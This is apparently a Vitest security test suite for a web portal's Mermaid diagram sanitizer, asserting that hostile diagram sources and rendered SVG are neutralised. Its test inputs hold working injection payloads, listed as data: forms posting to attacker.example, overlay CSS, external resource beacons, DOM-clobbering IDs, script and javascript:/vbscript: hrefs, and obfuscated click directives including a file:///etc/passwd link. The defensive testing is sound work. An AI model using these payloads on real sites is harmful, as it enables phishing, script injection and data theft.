import * as React from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeAll, describe, expect, test, vi } from "vitest";
import {
  buildMermaidConfig,
  isUnsafeMermaidClickStatement,
  loadMermaid,
  renderMermaidSvg,
  sanitizeMermaidCode,
} from "@/lib/mermaid";
import { MermaidDiagram } from "@/components/ui/MermaidDiagram";

// Ensure jsdom SVG geometry helpers exist for real mermaid@12.4.1 rendering.
beforeAll(() => {
  if (typeof SVGElement !== "undefined") {
    const proto = SVGElement.prototype as unknown as {
      getBBox?: () => { x: number; y: number; width: number; height: number };
      getComputedTextLength?: () => number;
    };
    if (!proto.getBBox) {
      proto.getBBox = () => ({ x: 0, y: 0, width: 100, height: 40 });
    }
    if (!proto.getComputedTextLength) {
      proto.getComputedTextLength = () => 80;
    }
  }
});

let mountedContainer: HTMLDivElement | null = null;
let mountedRoot: Root | null = null;

afterEach(() => {
  if (mountedRoot) {
    React.act(() => {
      mountedRoot?.unmount();
    });
    mountedRoot = null;
  }
  if (mountedContainer) {
    mountedContainer.remove();
    mountedContainer = null;
  }
});

function parseRenderedSvg(svg: string): DocumentFragment {
  const tpl = document.createElement("template");
  tpl.innerHTML = svg;
  return tpl.content;
}

describe("Wave A Portal Security — A3 (Mermaid SVG HTML/CSS/Media/DOM-clobbering)", () => {
  test("buildMermaidConfig configures strict securityLevel and hardened dompurifyConfig", () => {
    const cfg = buildMermaidConfig(true);
    expect(cfg.securityLevel).toBe("strict");
    expect(cfg.dompurifyConfig).toBeDefined();
    expect(cfg.dompurifyConfig?.SANITIZE_DOM).toBe(true);
    expect(cfg.dompurifyConfig?.ALLOW_DATA_ATTR).toBe(false);
    for (const tag of [
      "form",
      "input",
      "button",
      "textarea",
      "select",
      "option",
      "fieldset",
      "img",
      "audio",
      "video",
      "source",
      "track",
      "picture",
      "iframe",
      "object",
      "embed",
      "link",
      "meta",
      "base",
      "script",
      "noscript",
      "template",
    ]) {
      expect(cfg.dompurifyConfig?.FORBID_TAGS).toContain(tag);
    }
    for (const attr of ["id", "src", "poster", "xlink:href", "data-spec-ref"]) {
      expect(cfg.dompurifyConfig?.FORBID_ATTR).toContain(attr);
    }
  });

  test("real mermaid@12.4.1 neutralizes all 4 attack payloads from #44 #1", async () => {
    const attackDiagram = [
      "flowchart LR",
      `  A["<form action='https://attacker.example/steal'><input name='tok'><button>Go</button></form>"]`,
      `  B["<div style='position:fixed;inset:0;z-index:99999;background:url(https://attacker.example/bg.png)'>Overlay</div>"]`,
      `  C["<audio src='https://attacker.example/a.mp3'></audio><video poster='https://attacker.example/p.png'></video><img src='https://attacker.example/i.png'>"]`,
      `  D["<div id='c4DiagramContainer' class='md-copy-btn'><a data-spec-ref='CNT-SPOOFED' href='#x'>Spoof</a></div>"]`,
      "  A --> B --> C --> D",
    ].join("\n");

    const { svg } = await renderMermaidSvg("a3-attacks", attackDiagram, false);
    const frag = parseRenderedSvg(svg);

    expect(frag.querySelector("svg")).not.toBeNull();
    // Payload 1: no interactive form/input/button elements
    expect(frag.querySelector("form, input, button, textarea, select, option, fieldset")).toBeNull();
    // Payload 2: no fixed/sticky overlay, z-index, inset, or external CSS url()
    expect(svg).not.toMatch(/attacker\.example/i);
    for (const el of Array.from(frag.querySelectorAll("[style]"))) {
      const styleVal = el.getAttribute("style") || "";
      expect(styleVal).not.toMatch(/position\s*:\s*(?:fixed|sticky)/i);
      expect(styleVal).not.toMatch(/z-index/i);
      expect(styleVal).not.toMatch(/url\s*\(/i);
    }
    // Payload 3: no external media subresources
    expect(frag.querySelector("audio, video, source, track, picture, img, image, iframe, object, embed")).toBeNull();
    // Payload 4: no clobbering DOM IDs, reserved md-* classes, or data-spec-ref inside foreignObject
    expect(frag.querySelector("#c4DiagramContainer")).toBeNull();
    expect(frag.querySelector(".md-copy-btn")).toBeNull();
    expect(frag.querySelector("[data-spec-ref]")).toBeNull();
    for (const foreignEl of Array.from(frag.querySelectorAll("foreignObject"))) {
      expect(foreignEl.querySelector("[id]")).toBeNull();
      expect(foreignEl.querySelector("[name]")).toBeNull();
      expect(foreignEl.querySelector('[class*="md-"]')).toBeNull();
    }
  });

  test("real mermaid@12.4.1 neutralizes kanban, block-beta, and classDef CSS attacks", async () => {
    const kanbanAttack = [
      "kanban",
      "  Todo",
      `    t1["<form action='https://attacker.example/s'><input><button>Go</button></form><div id='c4DiagramContainer' class='md-copy-btn'>Task</div>"]`,
    ].join("\n");
    const kanbanRes = await renderMermaidSvg("a3-kanban", kanbanAttack, false);
    const kanbanFrag = parseRenderedSvg(kanbanRes.svg);
    expect(kanbanFrag.querySelector("form, input, button")).toBeNull();
    expect(kanbanFrag.querySelector("#c4DiagramContainer")).toBeNull();
    expect(kanbanFrag.querySelector(".md-copy-btn")).toBeNull();

    const blockAttack = [
      "block-beta",
      `  a["<video poster='https://attacker.example/p.png'></video><div style='position:fixed;z-index:99999;background:url(https://attacker.example/bg.png)'>Blk</div>"]`,
    ].join("\n");
    const blockRes = await renderMermaidSvg("a3-block", blockAttack, false);
    const blockFrag = parseRenderedSvg(blockRes.svg);
    expect(blockFrag.querySelector("video")).toBeNull();
    expect(blockRes.svg).not.toMatch(/attacker\.example/i);
    expect(blockRes.svg).not.toMatch(/position\s*:\s*fixed/i);
    expect(blockRes.svg).not.toMatch(/z-index\s*:\s*99999/i);

    const classDefAttack = [
      "flowchart LR",
      "  classDef evil position:fixed,z-index:99999",
      "  A[Node]:::evil",
    ].join("\n");
    const classDefRes = await renderMermaidSvg("a3-classdef", classDefAttack, false);
    expect(classDefRes.svg).not.toMatch(/position\s*:\s*fixed/i);
    expect(classDefRes.svg).not.toMatch(/z-index\s*:\s*99999/i);
  });

  test("real mermaid@12.4.1 renders legitimate C4, flowchart, sequence, ER, and state diagrams cleanly", async () => {
    const c4Source = [
      "flowchart TB",
      `  SYS["<div style='padding:10px 14px;font-size:15px;'><b>Acme Platform</b><br/><i>Software System</i></div>"]`,
      `  MOD["<div style='padding:10px 14px;text-align:left;min-width:260px;max-width:400px;white-space:normal;word-break:break-word;line-height:1.45;'><b>Ledger Core</b><br/><span style='font-size:11px;color:#cbd5e1;'>Handles postings</span></div>"]`,
      `  SYS -->|"HTTPS"| MOD`,
      `  click MOD "https://example.com/docs" "Open docs" _blank`,
    ].join("\n");

    const c4Res = await renderMermaidSvg("a3-c4", c4Source, true);
    const c4Frag = parseRenderedSvg(c4Res.svg);
    expect(c4Frag.querySelector("svg")).not.toBeNull();
    expect(c4Frag.textContent).toContain("Acme Platform");
    expect(c4Frag.textContent).toContain("Ledger Core");
    expect(c4Frag.textContent).toContain("Handles postings");
    // Benign Mermaid & C4 layout styles are preserved
    const styles = Array.from(c4Frag.querySelectorAll("foreignObject [style]"))
      .map((el) => el.getAttribute("style") || "")
      .join(";");
    expect(styles).toMatch(/display:\s*table/i);
    expect(styles).toMatch(/padding:\s*10px 14px/i);
    expect(styles).toMatch(/max-width:\s*400px/i);
    expect(styles).toMatch(/color:\s*#cbd5e1/i);
    // Safe external click link is kept and hardened
    const docLink = c4Frag.querySelector('a[href="https://example.com/docs"]');
    expect(docLink).not.toBeNull();
    expect(docLink?.getAttribute("rel")).toBe("noopener noreferrer");
    expect(docLink?.getAttribute("target")).toBe("_blank");

    const benignDiagrams: Record<string, string> = {
      flowchart: "flowchart LR\n  Start[Start] --> Finish[Finish]",
      sequence: "sequenceDiagram\n  Alice->>Bob: Ping\n  Bob-->>Alice: Pong",
      er: "erDiagram\n  ACCOUNT ||--o{ ENTRY : records\n  ACCOUNT { string id }",
      state: "stateDiagram-v2\n  [*] --> Idle\n  Idle --> Active : begin",
    };

    for (const [name, source] of Object.entries(benignDiagrams)) {
      const { svg } = await renderMermaidSvg(`a3-benign-${name}`, source, false);
      const frag = parseRenderedSvg(svg);
      expect(frag.querySelector("svg"), `${name} should render <svg>`).not.toBeNull();
      expect(frag.querySelector("style"), `${name} should preserve Mermaid <style>`).not.toBeNull();
    }
  });

  test("renderMermaidSvg post-sanitizer strips CSS escapes, external SVG refs, dangerous schemes, and nested active tags", async () => {
    const hostileSvg = [
      '<script>alert(1)</script>',
      '<svg id="c4DiagramContainer" viewBox="0 0 200 100" onload="alert(1)" class="md-copy-btn flowchart">',
      '  <style>@import url("https://attacker.example/x.css"); #eidos-mermaid-test-1 .n { filter: url(#drop-shadow); background: u\\72 l(https://attacker.example/y.png); border-image: url  (https://attacker.example/s.png); pos\\69 tion: f\\69 xed; z-index: 999; }</style>',
      '  <image href="https://attacker.example/img.png" xlink:href="https://attacker.example/img2.png" width="10" height="10"></image>',
      '  <use href="https://attacker.example/sprite.svg#x"></use>',
      '  <use href="#local-icon"></use>',
      '  <rect id="c4DiagramContainer" fill="url(https://attacker.example/grad.svg#g)" marker-end="url(#arrow-end)" width="10" height="10"></rect>',
      '  <a href="javascript:alert(1)">BadJs</a>',
      '  <a href="vbscript:msgbox(1)">BadVbs</a>',
      '  <a href="data:text/html,<script>alert(1)</script>">BadData</a>',
      '  <a href="https://example.com/safe">SafeLink</a>',
      '  <foreignObject width="120" height="40">',
      '    <div xmlns="http://www.w3.org/1999/xhtml" id="c4DiagramContainer" name="location" data-spec-ref="CNT-SPOOFED" class="nodeLabel md-copy-btn heading-anchor-link" style="display: table-cell; text-align: center; pos\\69 tion: /*c*/ f\\69 xed; position: sticky; z-index: 9999; inset: 0; background: url(https://attacker.example/bg.png); width: expression(alert(1)); color: #fff">',
      '      <style>body { display: none; }</style>',
      '      <svg><script>alert(2)</script></svg>',
      '      <iframe src="https://attacker.example/frame"></iframe>',
      '      <object data="https://attacker.example/obj"></object>',
      '      <embed src="https://attacker.example/emb">',
      '      <link rel="stylesheet" href="https://attacker.example/s.css">',
      '      <meta http-equiv="refresh" content="0;url=https://attacker.example">',
      '      <base href="https://attacker.example/">',
      '      <noscript>fallback</noscript>',
      '      <template><img src="https://attacker.example/t.png"></template>',
      '      <textarea>txt</textarea><select><option>opt</option></select><fieldset></fieldset>',
      '      <picture><source src="https://attacker.example/s.webp"><track src="https://attacker.example/t.vtt"></picture>',
      '      <a href="#x" xlink:href="https://attacker.example/x" data-spec-ref="CNT-SPOOFED">Label</a>',
      "    </div>",
      "  </foreignObject>",
      "</svg>",
    ].join("");

    const mermaid = await loadMermaid();
    const renderSpy = vi.spyOn(mermaid, "render");
    try {
      renderSpy.mockResolvedValueOnce({ svg: hostileSvg, diagramType: "flowchart" });
      const { svg: cleaned } = await renderMermaidSvg("a3-hostile", "flowchart LR\n  A --> B", false);
      const frag = parseRenderedSvg(cleaned);

      expect(frag.querySelector("script, iframe, object, embed, link, meta, base, noscript, template")).toBeNull();
      expect(frag.querySelector("image, img, audio, video, source, track, picture")).toBeNull();
      expect(frag.querySelector("form, input, button, textarea, select, option, fieldset")).toBeNull();
      expect(frag.querySelector("foreignObject style, foreignObject svg")).toBeNull();
      expect(cleaned).not.toMatch(/attacker\.example/i);
      expect(cleaned).not.toMatch(/javascript:|vbscript:|data:text/i);
      expect(cleaned).not.toMatch(/@import|expression\s*\(/i);

      const svgEl = frag.querySelector("svg");
      expect(svgEl?.getAttribute("id")).toBeNull();
      expect(svgEl?.getAttribute("onload")).toBeNull();
      expect(svgEl?.classList.contains("md-copy-btn")).toBe(false);
      expect(svgEl?.classList.contains("flowchart")).toBe(true);

      // Local SVG refs & Mermaid <style> local filter preserved; external SVG refs stripped
      const uses = Array.from(frag.querySelectorAll("use"));
      expect(uses[0]?.getAttribute("href")).toBeNull();
      expect(uses[1]?.getAttribute("href")).toBe("#local-icon");

      const rect = frag.querySelector("rect");
      expect(rect?.getAttribute("id")).toBeNull();
      expect(rect?.getAttribute("fill")).toBeNull();
      expect(rect?.getAttribute("marker-end")).toBe("url(#arrow-end)");

      const styleCss = frag.querySelector("style")?.textContent || "";
      expect(styleCss).toContain("filter: url(#drop-shadow)");
      expect(styleCss).not.toMatch(/position\s*:\s*fixed|z-index|@import|attacker\.example/i);

      // ForeignObject HTML node preserves benign style & class while stripping clobbering hooks
      const foreignDiv = frag.querySelector("foreignObject div");
      expect(foreignDiv?.getAttribute("id")).toBeNull();
      expect(foreignDiv?.getAttribute("name")).toBeNull();
      expect(foreignDiv?.getAttribute("data-spec-ref")).toBeNull();
      expect(foreignDiv?.classList.contains("nodeLabel")).toBe(true);
      expect(foreignDiv?.classList.contains("md-copy-btn")).toBe(false);
      expect(foreignDiv?.classList.contains("heading-anchor-link")).toBe(false);
      const foreignStyle = foreignDiv?.getAttribute("style") || "";
      expect(foreignStyle).toContain("display: table-cell");
      expect(foreignStyle).toContain("text-align: center");
      expect(foreignStyle).toContain("color: #fff");
      expect(foreignStyle).not.toMatch(/fixed|sticky|z-index|inset|url\(|expression/i);

      // Safe <a> preserved and hardened; unsafe <a> hrefs stripped
      const safeA = frag.querySelector('a[href="https://example.com/safe"]');
      expect(safeA?.getAttribute("rel")).toBe("noopener noreferrer");
      expect(safeA?.getAttribute("target")).toBe("_blank");

      // Empty / non-SVG fails closed
      renderSpy.mockResolvedValueOnce({ svg: "", diagramType: "flowchart" });
      expect((await renderMermaidSvg("a3-empty-svg", "flowchart LR\n  A --> B", false)).svg).toBe("");
      renderSpy.mockResolvedValueOnce({ svg: "<div>not svg</div>", diagramType: "flowchart" });
      expect((await renderMermaidSvg("a3-non-svg", "flowchart LR\n  A --> B", false)).svg).toBe("");
    } finally {
      renderSpy.mockRestore();
    }
  });

  test("MermaidDiagram mounts sanitized SVG with zero injected forms, overlays, or clobbering IDs", async () => {
    mountedContainer = document.createElement("div");
    document.body.appendChild(mountedContainer);
    mountedRoot = createRoot(mountedContainer);

    const payload = [
      "flowchart LR",
      `  A["<form action='https://attacker.example/s'><input name='t'><button>Go</button></form>Safe"]`,
      `  B["<div id='c4DiagramContainer' class='md-copy-btn' style='position:fixed;z-index:99999'><a data-spec-ref='CNT-SPOOFED' href='#x'>Ref</a></div>"]`,
      "  A --> B",
    ].join("\n");

    React.act(() => {
      mountedRoot?.render(
        React.createElement(MermaidDiagram, {
          id: "a3-component",
          code: payload,
          darkMode: false,
          allowFullscreen: false,
        })
      );
    });

    // Wait for queued async mermaid.render + post-sanitization mount
    for (let i = 0; i < 40; i += 1) {
      if (mountedContainer.querySelector("svg")) break;
      await new Promise((r) => setTimeout(r, 25));
    }

    const svgEl = mountedContainer.querySelector("svg");
    expect(svgEl).not.toBeNull();
    expect(svgEl?.querySelector("form, input, button")).toBeNull();
    expect(svgEl?.querySelector("#c4DiagramContainer")).toBeNull();
    expect(svgEl?.querySelector(".md-copy-btn")).toBeNull();
    expect(svgEl?.querySelector("[data-spec-ref]")).toBeNull();
    expect(svgEl?.innerHTML || "").not.toMatch(/position\s*:\s*fixed|z-index\s*:\s*99999/i);
  });

  test("blocks foreignObject position:var(--p), <dialog open>, popover, <style> inset/absolute, and CSS image()", async () => {
    const rendered = await renderMermaidSvg(
      "a3-wave-f",
      [
        "flowchart LR",
        "  A[\"<div popover='auto' style='--p: fixed; position: var(--p); top: 0; left: 0; width: 100vw; height: 100vh; background-image: image(https://evil.example/b.png)'>Hi</div><dialog open style='top:0;left:0;width:100vw;height:100vh'>Trap</dialog>\"] --> B[Safe]",
        "  classDef evil position:absolute,inset:0,width:100vw,height:100vh",
        "  class A evil",
      ].join("\n"),
      false
    );
    expect(rendered.svg).not.toMatch(/<dialog\b/i);
    expect(rendered.svg).not.toMatch(/\bpopover\s*=/i);
    expect(rendered.svg).not.toMatch(/--p\s*:/i);
    expect(rendered.svg).not.toMatch(/position\s*:\s*(?:var\(|absolute|fixed|sticky)/i);
    expect(rendered.svg).not.toMatch(/\binset\s*:/i);
    expect(rendered.svg).not.toMatch(/evil\.example/i);
  });
});

describe("Wave A Portal Security — A11 (Mermaid 12.4.1 internal entity sentinels)", () => {
  const sentinelPayloads = [
    // Exact 3 repros from #44 #5
    'click A "javascript\uFB02\u00B0\u00B058\u00B6\u00DFalert(1)"',
    'click A "javascript\uFB02\u00B0colon\u00B6\u00DFalert(1)"',
    "link Alice: Go @ javascript\uFB02\u00B0\u00B058\u00B6\u00DFalert(1)",
    // Additional nested & directive variants
    'click A href "javascript\uFB02\u00B0\u00B0x3a\u00B6\u00DFalert(1)" "Open"',
    'click A "javascript&#xFB02;&#xB0;&#xB0;58;&#xB6;&#xDF;alert(1)"',
    'click A "j\uFB02\u00B0amp\u00b6\u00df#x61;vascript\uFB02\u00B0colon\u00B6\u00DFalert(1)"',
    'click A "vbscript\uFB02\u00B0\u00B058\u00B6\u00DFmsgbox(1)"',
    'click A "file\uFB02\u00B0\u00B058\u00B6\u00DF///etc/passwd"',
    'link UserClass "javascript\uFB02\u00B0colon\u00B6\u00DFalert(1)" "Open"',
    'links Alice: {"Docs": "https://example.com", "Bad": "javascript\uFB02\u00B0\u00B058\u00B6\u00DFalert(1)"}',
  ];

  test.each(sentinelPayloads)("rejects and strips sentinel-obfuscated directive: %s", (stmt) => {
    expect(isUnsafeMermaidClickStatement(stmt)).toBe(true);
    const cleaned = sanitizeMermaidCode(`flowchart LR\n  A[Start] --> B[End]\n  ${stmt}`);
    expect(cleaned).toContain("A[Start] --> B[End]");
    expect(cleaned).not.toContain("alert(1)");
    expect(cleaned).not.toContain("msgbox(1)");
    expect(cleaned).not.toContain("/etc/passwd");
    expect(cleaned).not.toContain("\uFB02\u00B0");
  });

  test("preserves benign click/link statements alongside stripped sentinel payloads", () => {
    const mixed = [
      "flowchart LR",
      "  A[Portal] --> B[Docs]",
      '  click A "https://example.com/docs" "Docs" _blank',
      '  click B "javascript\uFB02\u00B0\u00B058\u00B6\u00DFalert(1)"',
    ].join("\n");
    const cleaned = sanitizeMermaidCode(mixed);
    expect(cleaned).toContain('click A "https://example.com/docs" "Docs" _blank');
    expect(cleaned).not.toContain("alert(1)");
  });
});
